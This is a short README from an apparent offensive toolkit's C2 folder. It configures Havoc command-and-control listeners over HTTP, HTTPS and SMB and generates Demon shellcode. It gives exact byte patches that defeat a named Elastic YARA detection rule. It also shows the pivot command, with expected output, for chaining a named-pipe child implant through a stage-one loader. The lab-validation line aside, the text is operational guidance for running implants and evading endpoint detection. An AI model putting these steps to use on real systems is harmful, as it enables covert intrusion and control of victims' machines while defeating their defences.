# c2/

C2 transport blending (validated in an isolated lab against Elastic Defend 9.6.2,
Detection mode).

## 1. HTTP / HTTPS listeners (Havoc)

- `http`: Payload `Http`, Hosts/Bind `192.168.139.151`, ports `80/80`.
- `https`: Payload `Https`, Hosts/Bind `192.168.139.151`, ports `443/443`.
- Generate payload with the matching listener (Agent `Demon`, Arch `x64`,
  Format `Windows Shellcode`).
- Scan the raw payload with the Elastic YARA rule set and patch the
  `Windows_Generic_Threat_3f390999` match (`0xc30`, 61 bytes):
  `48 89 D9` -> `48 8B CB` at offset `0xc31` (`mov rcx, rbx`, same semantics).
  Re-scan: 0 matches.

## 2. SMB pivot fallback (Havoc)

- `smb`: Payload `Smb`, Pipe Name `msagent` (teamserver prepends `\\.\pipe\`).
- Generate a `Windows Shellcode` payload for the `smb` listener, patch the same
  YARA match (`0xc31`), then run it through `stage1/agent.py` on the target.
  The payload opens `\\.\pipe\msagent` and waits.
- From an existing session console (e.g. the HTTPS `python.exe` session):

  ```
  pivot connect 127.0.0.1 msagent
  ```

  Expected output:

  ```
  Tasked demon to connect to a smb pivot: \\127.0.0.1\pipe\msagent
  [SMB] Connected to pivot agent [<parent-id>]--[<child-id>]
  ```

  A new pivot/child session appears in the sessions table.
